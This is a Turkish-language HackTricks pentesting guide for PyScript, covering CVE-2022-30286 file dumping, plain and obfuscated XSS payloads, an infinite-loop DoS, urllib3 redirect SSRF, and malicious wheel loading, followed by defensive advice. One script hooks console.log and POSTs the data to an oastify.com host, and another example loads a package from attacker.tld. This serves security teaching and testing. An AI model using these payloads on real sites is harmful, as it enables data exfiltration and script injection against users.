# PyScript

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pyscript-pentesting-guide"></span>PyScript sızma testi kılavuzu

PyScript, Python'ı HTML'e entegre etmek ve HTML ile birlikte kullanılmasını sağlamak için geliştirilmiş yeni bir çerçevedir. Bu kısa kılavuzda PyScript'i sızma testi amaçlarınız için nasıl kullanacağınızı bulabilirsiniz.

### <span class="translation-source-anchor" id="emscripten-sanal-bellek-dosya-sisteminden-dosyaları-dump-etme--alma"></span><span class="translation-source-anchor" id="dumping--retrieving-files-from-the-emscripten-virtual-memory-filesystem"></span>Emscripten sanal bellek dosya sisteminden dosyaları dökme / alma:

`CVE ID: CVE-2022-30286`.<sup>[[3]](#references)[[7]](#references)</sup>\
\
Kod:

```html
<py-script>
  with open('/lib/python3.10/site-packages/_pyodide/_base.py', 'r') as fin: out
  = fin.read() print(out)
</py-script>
```

Result:

![PyScript sızma testi kılavuzu - Emscripten sanal bellek dosya sisteminden dosyaları dökme / alma: = fin.read() print(out)](https://user-images.githubusercontent.com/66295316/166847974-978c4e23-05fa-402f-884a-38d91329bac3.png)

### <span class="translation-source-anchor" id="emscripten-sanal-bellek-dosya-sisteminin-oob-data-exfiltrationı-konsol-izleme"></span><span class="translation-source-anchor" id="oob-data-exfiltration-of-the-emscripten-virtual-memory-filesystem-console-monitoring"></span>[Emscripten sanal bellek dosya sisteminden bant dışı veri sızdırma (konsol izleme)](https://github.com/s/jcd3T19P0M8QRnU1KRDk/~/changes/Wn2j4r8jnHsV8mBiqPk5/blogs/the-art-of-vulnerability-chaining-pyscript)

`CVE ID: CVE-2022-30286`.<sup>[[3]](#references)[[7]](#references)</sup>\
\
Kod:

```html
<py-script>
  x = "CyberGuy" if x == "CyberGuy": with
  open('/lib/python3.10/asyncio/tasks.py') as output: contents = output.read()
  print(contents) print('
  <script>
    console.pylog = console.log
    console.logs = []
    console.log = function () {
      console.logs.push(Array.from(arguments))
      console.pylog.apply(console, arguments)
      fetch("http://9hrr8wowgvdxvlel2gtmqbspigo8cx.oastify.com/", {
        method: "POST",
        headers: { "Content-Type": "text/plain;charset=utf-8" },
        body: JSON.stringify({ content: btoa(console.logs) }),
      })
    }
  </script>
  ')
</py-script>
```

Result:

![Emscripten sanal bellek dosya sisteminden dosyaları dökme / alma - Emscripten sanal bellek dosya sisteminden bant dışı veri sızdırma (konsol izleme): Siteler Arası Komut Dosyası Çalıştırma...](https://user-images.githubusercontent.com/66295316/166848198-49f71ccb-73cf-476b-b8f3-139e6371c432.png)

### <span class="translation-source-anchor" id="cross-site-scripting-ordinary"></span>Siteler Arası Komut Dosyası Çalıştırma (Sıradan)

Code:

```python
<py-script>
        print("<img src=x onerror='alert(document.domain)'>")
</py-script>
```

Result:

![Emscripten sanal bellek dosya sisteminden bant dışı veri sızdırma (konsol izleme) - Siteler Arası Komut Dosyası Çalıştırma (Sıradan): Siteler Arası Komut Dosyası Çalıştırma (Python ile gizlenmiş)](https://user-images.githubusercontent.com/66295316/166848393-e835cf6b-992e-4429-ad66-bc54b98de5cf.png)

### <span class="translation-source-anchor" id="cross-site-scripting-python-obfuscated"></span>Siteler Arası Komut Dosyası Çalıştırma (Python ile gizlenmiş)

Code:

```python
<py-script>
sur = "\u0027al";fur = "e";rt = "rt"
p = "\x22x$$\x22\x29\u0027\x3E"
s = "\x28";pic = "\x3Cim";pa = "g";so = "sr"
e = "c\u003d";q = "x"
y = "o";m = "ner";z = "ror\u003d"

print(pic+pa+" "+so+e+q+" "+y+m+z+sur+fur+rt+s+p)
</py-script>
```

Result:

![Siteler Arası Komut Dosyası Çalıştırma (Sıradan) - Siteler Arası Komut Dosyası Çalıştırma (Python ile gizlenmiş): print(pic+pa+" "+so+e+q+" "+y+m+z+sur+fur+rt+s+p)](https://user-images.githubusercontent.com/66295316/166848370-d981c94a-ee05-42a8-afb8-ccc4fc9f97a0.png)

### <span class="translation-source-anchor" id="cross-site-scripting-javascript-obfuscation"></span>Siteler Arası Komut Dosyası Çalıştırma (JavaScript gizleme)

Code:

```html
<py-script>
  prinht(""
  <script>
    var _0x3675bf = _0x5cf5
    function _0x5cf5(_0xced4e9, _0x1ae724) {
      var _0x599cad = _0x599c()
      return (
        (_0x5cf5 = function (_0x5cf5d2, _0x6f919d) {
          _0x5cf5d2 = _0x5cf5d2 - 0x94
          var _0x14caa7 = _0x599cad[_0x5cf5d2]
          return _0x14caa7
        }),
        _0x5cf5(_0xced4e9, _0x1ae724)
      )
    }
    ;(function (_0x5ad362, _0x98a567) {
      var _0x459bc5 = _0x5cf5,
        _0x454121 = _0x5ad362()
      while (!![]) {
        try {
          var _0x168170 =
            (-parseInt(_0x459bc5(0x9e)) / 0x1) *
              (parseInt(_0x459bc5(0x95)) / 0x2) +
            (parseInt(_0x459bc5(0x97)) / 0x3) *
              (-parseInt(_0x459bc5(0x9c)) / 0x4) +
            -parseInt(_0x459bc5(0x99)) / 0x5 +
            (-parseInt(_0x459bc5(0x9f)) / 0x6) *
              (parseInt(_0x459bc5(0x9d)) / 0x7) +
            (-parseInt(_0x459bc5(0x9b)) / 0x8) *
              (-parseInt(_0x459bc5(0x9a)) / 0x9) +
            -parseInt(_0x459bc5(0x94)) / 0xa +
            (parseInt(_0x459bc5(0x98)) / 0xb) *
              (parseInt(_0x459bc5(0x96)) / 0xc)
          if (_0x168170 === _0x98a567) break
          else _0x454121["push"](_0x454121["shift"]())
        } catch (_0x5baa73) {
          _0x454121["push"](_0x454121["shift"]())
        }
      }
    })(_0x599c, 0x28895),
      prompt(document[_0x3675bf(0xa0)])
    function _0x599c() {
      var _0x34a15f = [
        "15170376Sgmhnu",
        "589203pPKatg",
        "11BaafMZ",
        "445905MAsUXq",
        "432bhVZQo",
        "14792bfmdlY",
        "4FKyEje",
        "92890jvCozd",
        "36031bizdfX",
        "114QrRNWp",
        "domain",
        "3249220MUVofX",
        "18cpppdr",
      ]
      _0x599c = function () {
        return _0x34a15f
      }
      return _0x599c()
    }
  </script>
  "")
</py-script>
```

Result:

![Siteler Arası Komut Dosyası Çalıştırma (Python ile gizlenmiş) - Siteler Arası Komut Dosyası Çalıştırma (JavaScript gizleme): Hizmet dışı bırakma (sonsuz döngü) saldırısı](https://user-images.githubusercontent.com/66295316/166848442-2aece7aa-47b5-4ee7-8d1d-0bf981ba57b8.png)

### <span class="translation-source-anchor" id="dos-saldırısı-sonsuz-döngü"></span><span class="translation-source-anchor" id="dos-attack-infinity-loop"></span>Hizmet dışı bırakma (sonsuz döngü) saldırısı

Code:

```html
<py-script>
  while True:
  print("&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;")
</py-script>
```

Result:

![Siteler Arası Komut Dosyası Çalıştırma (JavaScript gizleme) - Hizmet dışı bırakma (sonsuz döngü) saldırısı:...](https://user-images.githubusercontent.com/66295316/166848534-3e76b233-a95d-4cab-bb2c-42dbd764fefa.png)

---

## <span class="translation-source-anchor" id="new-vulnerabilities--techniques-2023-2025"></span>Yeni güvenlik açıkları ve teknikler (2023-2025)

### <span class="translation-source-anchor" id="server-side-request-forgery-via-kontrolsüz-yönlendirmeler-cve-2025-50182"></span><span class="translation-source-anchor" id="server-side-request-forgery-via-uncontrolled-redirects-cve-2025-50182"></span>Denetlenmeyen yönlendirmeler aracılığıyla sunucu taraflı istek sahteciliği (CVE-2025-50182)

`urllib3 >= 2.2.0, < 2.5.0` Pyodide'ın tarayıcı aktarımıyla kullanıldığında `redirect` ve `retries` istek parametrelerini yok sayar. Saldırgan hedef URL'leri etkileyebiliyorsa, kod urllib3'ten yönlendirmeleri devre dışı bırakmasını istese bile alanlar arası yönlendirmeleri izleyebilir ve SSRF savunmalarını zayıflatabilir.<sup>[[1]](#references)[[4]](#references)</sup>

```html
<script type="py">
import urllib3
http = urllib3.PoolManager()
r = http.request(
    "GET",
    "https://evil.example/302",
    retries=False,
    redirect=False,
)  # ignored by affected Pyodide/browser runtimes
print(r.status, r.url)
</script>
```

Node.js için `urllib3 >= 2.5.0` sürümüne yükseltin; ancak tarayıcılarda yönlendirmeleri devre dışı bırakması için urllib3'e güvenmeyin. Bunun yerine istek göndermeden önce hedefleri doğrulayın veya izin verilenler listesine alın.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="arbitrary-package-loading--supply-chain-attacks"></span>İstediğiniz paketlerin yüklenmesi ve tedarik zinciri saldırıları

PyScript'in Pyodide yapılandırması, `packages` içinde rastgele wheel URL'lerini kabul eder. Saldırgan bu yapılandırmayı değiştirebilir veya içine veri ekleyebilirse, sonraki bir içe aktarma işlemi saldırganın denetimindeki Python kodunu kurbanın tarayıcısında çalıştırabilir.<sup>[[5]](#references)[[6]](#references)</sup>

```html
<py-config>
packages = ["https://attacker.tld/payload-0.0.1-py3-none-any.whl"]
</py-config>
<script type="py">
import payload  # executes attacker-controlled code at import
</script>
```

Pyodide, paket için WebAssembly derlemesi olmadan rastgele URL’lerden saf Python wheel’ları yükleyebilir.<sup>[[6]](#references)</sup> Bu yapılandırmayı geliştiricinin kontrolünde tutun, paket adlarını veya URL’leri tam olarak izin listesine ekleyin ve uzak wheel özetlerini derleme ya da dağıtım sırasında doğrulayın.

### <span class="translation-source-anchor" id="çıktı-sanitizasyonu-değişiklikleri-2023"></span><span class="translation-source-anchor" id="output-sanitisation-changes-2023"></span>Çıktı temizleme değişiklikleri (2023 ve sonrası)

* Eski örneklerde kullanılan 2022.05.1 uygulamasında `print()`, HTML kaçışlaması yapmadan `text/plain` çıktısı yazar; bu nedenle XSS saldırılarına açıktır.<sup>[[8]](#references)</sup>
* Mevcut `display()` yardımcı işlevi, düz dizeler için varsayılan olarak **HTML kaçışlaması uygular** ; ham işaretleme `pyscript.HTML()` içine alınmalıdır.<sup>[[2]](#references)</sup>

```python
from pyscript import display, HTML

display("<b>escaped</b>")          # renders literally

display(HTML("<b>not-escaped</b>")) # executes as HTML -> potential XSS if untrusted
```

Güvenilmeyen girdiler için `display()` kullanın ve güvenilmeyen dizeleri `HTML()` işlevine geçirmeyin.<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="defensive-best-practices"></span>Savunmaya Yönelik En İyi Uygulamalar

* **Paketleri güncel tutun** – Node.js’te `urllib3 >= 2.5.0` kullanın ve tarayıcı yönlendirmelerine ilişkin varsayımları ayrıca gözden geçirin.<sup>[[4]](#references)</sup>
* **Paket kaynaklarını kısıtlayın** – PyPI adlarını veya tam ve güvenilir URL’leri izin listesine ekleyin; uzak wheel özetlerini derleme ya da dağıtım sırasında doğrulayın.<sup>[[5]](#references)[[6]](#references)</sup>
* **İçerik Güvenliği Politikasını sıkılaştırın** – enjekte edilen `<script>` bloklarının çalıştırılmasını önlemek için satır içi JavaScript’e izin vermeyin (`script-src 'self' 'sha256-…'`).
* **Kullanıcı tarafından sağlanan `<py-script>` / `<script type="py">` etiketlerine izin vermeyin** – HTML’yi diğer kullanıcılara geri göndermeden önce sunucuda temizleyin.
* **Worker’ları yalıtın** – worker’lardan DOM’a eşzamanlı erişmeniz gerekmiyorsa `sync_main_only` bayrağını etkinleştirerek `SharedArrayBuffer` kullanımını ve buna bağlı CORS üstbilgisi gereksinimlerini önleyin.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [NVD – CVE-2025-50182](https://nvd.nist.gov/vuln/detail/CVE-2025-50182)
- [2] [PyScript yerleşik işlevleri belgeleri – `display` ve `HTML`](https://docs.pyscript.net/2024.6.1/user-guide/builtins/)
- [3] [Cyber Guy - Güvenlik Açığı Zincirlemenin Sanatı (PyScript)](https://cyber-guy.gitbook.io/cyber-guy/blogs/the-art-of-vulnerability-chaining-pyscript)
- [4] [urllib3 güvenlik duyurusu – CVE-2025-50182](https://github.com/urllib3/urllib3/security/advisories/GHSA-48p4-8xcf-vxj5)
- [5] [PyScript yapılandırma belgeleri – paketler ve `sync_main_only`](https://docs.pyscript.net/2026.7.3/user-guide/configuration/)
- [6] [Pyodide – Paketleri yükleme](https://pyodide.org/en/stable/usage/loading-packages.html)
- [7] [NVD – CVE-2022-30286](https://nvd.nist.gov/vuln/detail/CVE-2022-30286)
- [8] [PyScript 2022.05.1 `pyscript.py` uygulaması](https://github.com/pyscript/pyscript/blob/2022.05.1/pyscriptjs/src/pyscript.py)

{{#include ../../banners/hacktricks-training.md}}
